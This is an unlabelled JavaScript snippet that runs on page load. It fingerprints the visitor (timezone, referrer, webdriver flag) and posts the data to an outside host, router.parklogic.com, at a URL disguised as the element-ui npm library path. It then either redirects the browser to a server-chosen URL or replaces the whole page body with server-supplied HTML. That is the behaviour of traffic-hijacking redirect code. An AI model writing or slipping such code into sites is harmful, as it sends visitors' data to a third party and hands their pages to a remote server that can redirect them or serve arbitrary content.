(() => {
  "use strict";
  const ROUTER = "https://router.parklogic.com/npm/element-ui/lib/index.js";
  const profile = {
    adBlockingDetected: false,
    timezoneBrowser: Intl.DateTimeFormat().resolvedOptions().timeZone,
    referrer: document.referrer,
    webdriver: navigator.webdriver,
    gpu: null
  };
  function sendProfile(done) {
    const xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function () {
      if (this.readyState !== 4) return;
      const answer = this.responseText;
      if (answer.startsWith("http")) {
        window.location.replace(answer);
      } else {
        done(answer);
      }
    };
    xhr.open("POST", ROUTER, true);
    xhr.send(JSON.stringify({ parameters: profile }));
  }
  const first = !/(?:^|;\s*)visited=/.test(document.cookie);
  if (first) {
    document.cookie = `visited=${btoa(location.href)};max-age=5`;
    sendProfile((html) => {
      document.body.innerHTML = html;
    });
  }
})();
